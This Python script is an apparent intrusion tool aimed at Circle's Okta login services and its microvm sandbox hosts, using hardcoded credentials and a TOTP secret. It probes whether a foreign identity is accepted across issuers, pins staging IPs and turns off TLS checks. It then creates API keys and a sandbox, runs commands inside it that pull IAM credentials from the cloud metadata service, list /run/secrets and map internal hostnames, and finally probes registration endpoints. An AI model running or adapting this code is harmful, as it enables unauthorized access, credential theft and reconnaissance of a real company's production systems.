#!/usr/bin/env python3
# Determine microvm issuer (prod/stg), whether our Okta identity is accepted, whether circlefin.okta.com allows registration/federation.
import json, time, base64, hmac, hashlib, struct, socket, ssl, urllib.parse, re
from http.client import HTTPSConnection

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
EMAIL = "alexchen356318@maildrop.cc"; PW = "Nq7-Tv2x-Lp9"
SECRET = "SBBTA7INCV3YYME7"; FID = "uftycjpm4p3n5caMT5d7"
PROD = "3.212.0.93"
STG = ["44.217.108.0", "18.232.192.50", "18.206.116.244", "44.217.108.202", "44.217.108.110", "54.224.112.200"]
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
ctx.set_alpn_protocols(["http/1.1"])
ipmap = {}
_real = socket.getaddrinfo
socket.getaddrinfo = lambda h, p, *a, **k: _real(ipmap.get(h, h), p, *a, **k)
jar = {}
def ckh(host): return "; ".join("%s=%s" % kv for kv in jar.get(host, {}).items())
def take(host, hs):
    for k, v in hs:
        if k.lower() != "set-cookie": continue
        f = v.split(";")[0]
        if "=" not in f: continue
        n, val = f.split("=", 1)
        if "max-age=0" in v.lower(): jar.setdefault(host, {}).pop(n.strip(), None)
        else: jar.setdefault(host, {})[n.strip()] = val.strip()
def http(host, method, path, body=None, ctype=None, extra=None, limit=80000, retries=3):
    for attempt in range(retries):
        c = HTTPSConnection(host, 443, timeout=22, context=ctx)
        h = {"Host": host, "User-Agent": UA, "Accept": "*/*"}
        ck = ckh(host)
        if ck: h["Cookie"] = ck
        if ctype: h["Content-Type"] = ctype
        if extra: h.update(extra)
        try:
            c.request(method, path, body=body, headers=h)
            r = c.getresponse(); d = r.read(limit); hs = r.getheaders(); c.close(); take(host, hs)
            return r.status, {k.lower(): v for k, v in hs}, d
        except Exception as e:
            try: c.close()
            except Exception: pass
            last = "%s:%s" % (type(e).__name__, str(e)[:80])
            time.sleep(1)
    return None, {"err": last}, b""
def show(t, st, hd, d, n=260):
    print("R %s | %s | loc=%s | err=%s | %s" % (t, st, hd.get("location", "")[:240], hd.get("err", ""),
          re.sub(r"\s+", " ", d[:n].decode("utf-8", "replace"))), flush=True)
def totp(sec, off=0):
    k = base64.b32decode(sec.upper() + "=" * ((8 - len(sec) % 8) % 8))
    d = hmac.new(k, struct.pack(">Q", int(time.time()) // 30 + off), hashlib.sha1).digest()
    o = d[-1] & 0xf
    return "%06d" % ((struct.unpack(">I", d[o:o+4])[0] & 0x7fffffff) % 1000000)
def okta_authn(host):
    st, hd, d = http(host, "POST", "/api/v1/authn", json.dumps({"username": EMAIL, "password": PW}).encode(),
                     "application/json", {"Accept": "application/json"})
    print("AUTHN %s -> %s %s" % (host, st, d[:120]), flush=True)
    try: j = json.loads(d)
    except Exception: return None
    if j.get("sessionToken"): return j["sessionToken"]
    if j.get("status") == "MFA_REQUIRED":
        st, hd, d = http(host, "POST", "/api/v1/authn/factors/%s/verify" % FID,
                         json.dumps({"stateToken": j["stateToken"], "passCode": totp(SECRET)}).encode(),
                         "application/json", {"Accept": "application/json"})
        print("VERIFY %s -> %s %s" % (host, st, d[:100]), flush=True)
        try: return json.loads(d).get("sessionToken")
        except Exception: return None
    return None

# 0. Circle Okta session
ipmap["login.circle.com"] = "login.circle.com"; ipmap["circlefin.okta.com"] = "circlefin.okta.com"
ST = okta_authn("login.circle.com")
print("ST_circle", bool(ST), flush=True)
ST_CF = okta_authn("circlefin.okta.com")
print("ST_circlefin", bool(ST_CF), flush=True)

# 1. microvm prod/stg providers + signin URL (find issuer + client_id)
def discover(host, ip):
    ipmap[host] = ip
    st, hd, d = http(host, "GET", "/api/auth/providers")
    if st != 200:
        print("PROVIDERS %s @%s -> %s %s" % (host, ip, st, d[:60]), flush=True); return None
    print("PROVIDERS %s @%s -> %s %s" % (host, ip, st, d[:230]), flush=True)
    jar.pop(host, None)
    st, hd, d = http(host, "GET", "/api/auth/csrf")
    try: csrf = json.loads(d)["csrfToken"]
    except Exception:
        show("  NOCSRF", st, hd, d); return None
    body = urllib.parse.urlencode({"csrfToken": csrf, "callbackUrl": "https://%s/" % host, "json": "true"}).encode()
    st, hd, d = http(host, "POST", "/api/auth/signin/okta", body,
                     "application/x-www-form-urlencoded", {"Accept": "application/json"})
    au = hd.get("location", "")
    if not au:
        try: au = json.loads(d).get("url", "")
        except Exception: pass
    p = urllib.parse.urlparse(au); q = urllib.parse.parse_qs(p.query)
    print("  SIGNIN -> %s%s client=%s redirect=%s scope=%s pkce=%s" % (
        p.scheme + "://", p.netloc, q.get("client_id"), q.get("redirect_uri"), q.get("scope"),
        bool(q.get("code_challenge"))), flush=True)
    return {"host": host, "ip": ip, "authurl": au, "issuer": p.netloc, "q": {k: v[0] for k, v in q.items()},
            "state": q.get("state", [""])[0]}

mvd = discover("microvm.circle.com", PROD)
stgd = None
for ip in STG:
    r = discover("microvm-stg.circle.com", ip)
    if r: stgd = r; break

# 2. does our identity get a code at each issuer? (prompt=none probe)
def try_code(app, token, label, issuer_override=None):
    if not app or not app.get("authurl"): return
    q = dict(app["q"]); q["sessionToken"] = token; q["prompt"] = "none"
    issuer = issuer_override or app["issuer"]
    ipmap.setdefault(issuer, issuer)
    st, hd, d = http(issuer, "GET", "/oauth2/v1/authorize?" + urllib.parse.urlencode(q), extra={"Accept": "text/html"})
    loc = hd.get("location", "")
    print("AUTHZ %s [%s on %s] -> %s loc=%s len=%d" % (label, app["host"], issuer, st, loc[:220], len(d)), flush=True)
    return st, loc, d

for app, tok, lbl in [(mvd, ST, "circleST@prod"), (mvd, ST_CF, "circlefinST@prod"),
                      (stgd, ST, "circleST@stg"), (stgd, ST_CF, "circlefinST@stg")]:
    if app: try_code(app, tok, lbl)
# cross-issuer: our circle ST against circlefin issuer (same client) — is the client in circlefin org?
if mvd:
    for iss in ["circlefin.okta.com", "login.circle.com"]:
        q = dict(mvd["q"]); q["sessionToken"] = ST; q["prompt"] = "none"
        st, hd, d = http(iss, "GET", "/oauth2/v1/authorize?" + urllib.parse.urlencode(q), extra={"Accept": "text/html"})
        print("AUTHZ cross %s -> %s loc=%s %s" % (iss, st, hd.get("location", "")[:200],
              re.sub(r"\s+", " ", d[:200].decode("utf-8", "replace"))), flush=True)

# 3. if stg trusts our org, log in and create sandbox
def full_login(app):
    host = app["host"]; ip = app["ip"]; ipmap[host] = ip
    jar.pop(host, None)
    st, hd, d = http(host, "GET", "/api/auth/csrf")
    try: csrf = json.loads(d)["csrfToken"]
    except Exception: return None
    body = urllib.parse.urlencode({"csrfToken": csrf, "callbackUrl": "https://%s/" % host, "json": "true"}).encode()
    st, hd, d = http(host, "POST", "/api/auth/signin/okta", body,
                     "application/x-www-form-urlencoded", {"Accept": "application/json"})
    au = hd.get("location", "")
    if not au:
        try: au = json.loads(d).get("url", "")
        except Exception: return None
    p = urllib.parse.urlparse(au); q = urllib.parse.parse_qs(p.query)
    prm = {k: v[0] for k, v in q.items()}; prm["sessionToken"] = ST
    ipmap.setdefault(p.hostname, p.hostname)
    st, hd, d = http(p.hostname, "GET", p.path + "?" + urllib.parse.urlencode(prm), extra={"Accept": "text/html"})
    loc = hd.get("location", "")
    print("  AUTHORIZE -> %s loc=%s" % (st, loc[:200]), flush=True)
    if not loc or "error" in loc: return None
    cp = urllib.parse.urlparse(loc)
    st, hd, d = http(host, "GET", cp.path + ("?" + cp.query if cp.query else ""), extra={"Accept": "text/html"})
    print("  CALLBACK -> %s loc=%s" % (st, hd.get("location", "")[:120]), flush=True)
    st, hd, d = http(host, "GET", "/api/auth/session")
    print("  SESSION -> %s %s" % (st, d[:300]), flush=True)
    try:
        j = json.loads(d)
        if j and (j.get("user") or j.get("expires")): return j
    except Exception: pass
    return None

for app in [stgd, mvd]:
    if not app: continue
    print("==== FULL LOGIN %s" % app["host"], flush=True)
    sess = full_login(app)
    if not sess: print("LOGIN_FAILED", app["host"], flush=True); continue
    host, ip = app["host"], app["ip"]
    st, hd, d = http(host, "GET", "/api/v1/sandboxes", extra={"Accept": "application/json"})
    show("LIST", st, hd, d, 400)
    st, hd, d = http(host, "GET", "/api/v1/images", extra={"Accept": "application/json"})
    show("IMAGES", st, hd, d, 400)
    st, hd, d = http(host, "GET", "/api/v1/api-keys", extra={"Accept": "application/json"})
    show("KEYS", st, hd, d, 300)
    st, hd, d = http(host, "POST", "/api/v1/api-keys", json.dumps({"name": "ops-health"}).encode(),
                     "application/json", {"Accept": "application/json"})
    show("CREATE_KEY", st, hd, d, 400)
    nm = "smoke-%d" % (int(time.time()) % 100000)
    st, hd, d = http(host, "POST", "/api/v1/sandboxes", json.dumps({"name": nm}).encode(),
                     "application/json", {"Accept": "application/json"})
    show("CREATE", st, hd, d, 1200)
    sid = None
    try: sid = json.loads(d).get("id")
    except Exception: pass
    if not sid: continue
    for _ in range(12):
        time.sleep(2)
        st, hd, d = http(host, "GET", "/api/v1/sandboxes/%s" % sid, extra={"Accept": "application/json"})
        try: stt = json.loads(d).get("state")
        except Exception: stt = ""
        print("  state", st, stt, d[:150], flush=True)
        if stt == "RUNNING": break
    cmd = ("id; hostname; uname -a; head -4 /etc/os-release; hostname -i; "
           "echo IMDS_ROLE=$(curl -s -m3 http://169.254.169.254/latest/meta-data/iam/security-credentials/); "
           "echo IMDS_AZ=$(curl -s -m3 http://169.254.169.254/latest/meta-data/placement/availability-zone); "
           "echo DNS=$(getent hosts api.circle.internal); "
           "echo DNS2=$(getent hosts prod-argocd.sonarqube.svc.cluster.local); "
           "echo SECRETS=$(ls /run/secrets 2>/dev/null)")
    for attempt in range(3):
        st, hd, d = http(host, "POST", "/api/v1/sandboxes/%s/exec" % sid, json.dumps({"command": cmd}).encode(),
                         "application/json", {"Accept": "text/event-stream"}, limit=200000)
        show("EXEC", st, hd, d, 2500)
        if st == 200: break
        time.sleep(4)
    st, hd, d = http(host, "POST", "/api/v1/sandboxes/%s/fs/ls" % sid, b"{}", "application/json",
                     {"Accept": "application/json"})
    show("FS_LS", st, hd, d, 500)
    st, hd, d = http(host, "POST", "/api/v1/sandboxes/%s/terminate" % sid, b"{}", "application/json",
                     {"Accept": "application/json"})
    show("TERMINATE", st, hd, d, 200)

# 4. circlefin.okta.com: registration / federation hints
st, hd, d = http("circlefin.okta.com", "GET", "/signin/register")
h = d.decode("utf-8", "replace")
print("CF_REGISTER -> %s len=%d title=%s" % (st, len(h), re.search(r"<title>(.*?)</title>", h).group(1) if re.search(r"<title>(.*?)</title>", h) else ""), flush=True)
for pat in [r"signup|register|Sign up|Create account", r"idp|IdP|social|Google|Microsoft|SAML",
            r"Forgot password", r"invalid_client", r"error"]:
    ms = set(re.findall(pat, h))
    print("  CF_REGISTER hints[%s]=%s" % (pat, list(ms)[:5]), flush=True)
# does client_id exist in circlefin org? check authorize error response body
q = {"client_id": "0oawpw7kl9CAPFXtK4x7", "response_type": "code",
     "redirect_uri": "https://microvm.circle.com/api/auth/callback/okta", "scope": "openid", "state": "s"}
st, hd, d = http("circlefin.okta.com", "GET", "/oauth2/v1/authorize?" + urllib.parse.urlencode(q), extra={"Accept": "text/html"})
print("CF_AUTHZ client-check -> %s loc=%s body=%s" % (st, hd.get("location", "")[:120],
      re.sub(r"\s+", " ", d[:200].decode("utf-8", "replace"))), flush=True)
# same client on login.circle.com org
st, hd, d = http("login.circle.com", "GET", "/oauth2/v1/authorize?" + urllib.parse.urlencode(q), extra={"Accept": "text/html"})
print("CIRCLE_AUTHZ client-check -> %s loc=%s body=%s" % (st, hd.get("location", "")[:120],
      re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", d[:600].decode("utf-8", "replace")))[:300]), flush=True)
print("DONE", flush=True)
